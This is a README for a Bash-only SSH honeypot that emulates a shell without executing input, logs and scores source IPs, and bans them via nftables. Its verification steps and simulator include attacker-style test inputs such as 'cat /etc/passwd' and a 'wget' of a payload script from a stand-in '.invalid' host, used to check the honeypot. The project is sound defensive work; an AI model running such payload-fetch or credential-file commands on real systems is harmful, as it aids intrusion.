# Live SSH Honeypot & Threat Profiler

This project is a Bash-only TCP honeypot with a static, non-executing shell
emulator. It records sanitized events, scores source IPs, and adds threshold
bans to a dedicated nftables table. It is not an SSH implementation: the
banner and prompts are a decoy over TCP, not an SSH handshake.

## Architecture

```text
TCP client
    |
    v
socat listener (fork per connection)
    |
    v
session_handler.sh -- static command cases; no host command execution
    |
    v
/tmp/honeypot.fifo
    |
    v
analyzer.sh -- event log + per-IP scores -- nftables blacklist set
    |
    +--> logs/honeypot.log --> dashboard.sh
```

## Installation and operation

On a Linux host with Bash 4+, install `socat`, `nftables`, `awk`, `tput`,
`coreutils`, and `procps` (for `pkill`). The optional simulator also uses
`socat`; netcat is not required. Run the controller as root because it
creates a dedicated nftables table and listens on the configured port:

```sh
chmod +x honeypotctl.sh bin/*.sh tests/*.sh
sudo ./honeypotctl.sh start
./honeypotctl.sh status
sudo ./honeypotctl.sh dashboard
sudo ./honeypotctl.sh stop
```

Edit `config/honeypot.conf` before starting to change the port, FIFO, log
location, delays, ban threshold, timeout, or whitelist. The default listener
accepts on all IPv4 interfaces; restrict access to TCP/2222 at the host or
network perimeter, or change the `TCP-LISTEN` address in `bin/listener.sh`
before exposing the service. Existing `inet honeypot` nftables tables and
FIFO paths are deliberately not overwritten.

The controller creates only its own `inet honeypot` table, with a timed IPv4
blacklist set and a drop rule scoped to the configured listener port. Stop
deletes that table, its FIFO, and its PID file; it does not flush other
nftables tables. If the controller is forcibly killed, inspect the dedicated
table and FIFO before manually cleaning up stale state. Listener and
supervisor diagnostics are appended to `logs/controller.log`; event records
are kept separately in `logs/honeypot.log`.

## Three-pane tmux demo

In the project directory, create three panes:

```sh
tmux new-session -d -s honeypot
tmux split-window -h
tmux split-window -v
tmux select-pane -t 0
tmux send-keys 'sudo ./honeypotctl.sh start' C-m
tmux select-pane -t 1
tmux send-keys 'sudo ./honeypotctl.sh dashboard' C-m
tmux select-pane -t 2
tmux send-keys 'sudo ./tests/attack_sim.sh' C-m
tmux attach -t honeypot
```

The simulator connects only to `127.0.0.2` through `127.0.0.11` using `socat`,
binds each client to its corresponding loopback address, and paces its
synthetic login and command input using the configured `TARPIT_DELAY`. It
sends a non-resolving `example.invalid` URL. The default threshold of `50` is
enough: each session scores 5 for connect, 10 for authentication, 15 per
enumeration command, and 50 for the wget attempt.

## Host-isolation verification

1. Review `bin/session_handler.sh`: user-supplied lines are read as data and
   matched only by a static `case`; there is no `eval`, `bash -c`, shell
   expansion of a command string, or host-side command dispatch.
2. Send `id`, `uname -a`, `cat /etc/passwd`, and a made-up command. The output
   is fixed text from the emulator and does not describe the actual host.
3. Send `wget http://example.invalid/payload.sh`; the handler records the
   attempted command and returns a fixed response. It does not invoke wget,
   curl, or another client.
4. Confirm events appear in `logs/honeypot.log`, then run
   `sudo nft list table inet honeypot` to inspect only the dedicated rules.
   The test URL uses the reserved `.invalid` domain, and the simulator targets
   loopback addresses only.
5. Password input is intentionally discarded after the prompt; logs and the
   dashboard retain only a redacted password-attempt count, never plaintext.
